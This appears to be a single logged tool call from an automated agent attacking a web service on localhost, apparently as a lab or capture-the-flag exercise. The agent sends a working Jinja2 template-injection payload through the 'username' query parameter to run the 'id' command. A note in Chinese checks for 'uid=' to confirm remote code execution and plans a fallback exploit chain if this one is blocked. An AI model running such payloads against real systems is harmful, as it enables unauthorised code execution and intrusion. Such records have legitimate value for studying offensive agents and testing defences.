# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; 若返回uid=则RCE成功，若500则lipsum链也被阻断，尝试cycler链","directly_call_identifier":"ssti_lipsum_globals_rce","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"uid=","method":"GET","query-params":"username={{lipsum.__globals__['os'].popen('id').read()}}","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32828/"}}
```

